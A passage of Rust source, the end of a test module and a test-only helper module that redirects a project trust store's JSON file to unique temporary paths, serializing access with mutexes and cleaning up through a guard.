                assert!(load_trust_at(file).is_empty(), "dropped: {store}");
            }
            // unknown keys are tolerated — a newer store still reads
            std::fs::write(
                file,
                serde_json::json!([{ "path": path, "approved_at": "2026-12-16" }]).to_string(),
            )
            .unwrap();
            assert_eq!(trust_status_at(file, &proj), TrustStatus::Trusted);
        });
    }
}

/// Shared with sibling test modules (conventions, fshooks): a test-only
/// redirection of the trust store path. The workspace forbids `unsafe`,
/// so the environment itself is never mutated — [`trust_file`] consults
/// this override when compiled for tests.
#[cfg(any(test, feature = "test-util"))]
pub mod test_support {
    #![allow(clippy::unwrap_used, clippy::expect_used)]

    use std::path::{Path, PathBuf};

    static TRUST_FILE: parking_lot::Mutex<Option<PathBuf>> = parking_lot::Mutex::new(None);

    static FILE_LOCK: parking_lot::Mutex<()> = parking_lot::Mutex::new(());

    pub fn current_file() -> Option<PathBuf> {
        TRUST_FILE.lock().clone()
    }

    pub fn uniq(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!(
            "ka-trust-{name}-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.subsec_nanos())
                .unwrap_or(0)
        ));
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    /// Runs `f` with the trust store redirected to a fresh temp file.
    /// Serialized: the override is process-global.
    pub fn with_trust_file<T>(f: impl FnOnce(&Path) -> T) -> T {
        let _lock = FILE_LOCK.lock();
        let dir = uniq("store");
        let file = dir.join("state/ka/trust.json");
        *TRUST_FILE.lock() = Some(file.clone());
        let out = f(&file);
        *TRUST_FILE.lock() = None;
        let _ = std::fs::remove_dir_all(&dir);
        out
    }

    /// Redirect the trust store until the returned guard drops — usable
    /// across `.await` points in async tests. Holds [`FILE_LOCK`] for the
    /// guard's lifetime, so it is serialized against `with_trust_file`
    /// and other guards.
    pub fn trust_guard() -> (PathBuf, TrustGuard) {
        let lock = FILE_LOCK.lock();
        let dir = uniq("store");
        let file = dir.join("state/ka/trust.json");
        *TRUST_FILE.lock() = Some(file.clone());
        (
            file,
            TrustGuard {
                dir: Some(dir),
                _lock: Some(lock),
            },
        )
    }

    pub struct TrustGuard {
        dir: Option<PathBuf>,
        _lock: Option<parking_lot::MutexGuard<'static, ()>>,
    }

    impl Drop for TrustGuard {
        fn drop(&mut self) {
            *TRUST_FILE.lock() = None;
            if let Some(dir) = self.dir.take() {
                let _ = std::fs::remove_dir_all(dir);
            }
            drop(self._lock.take());
        }
    }
}
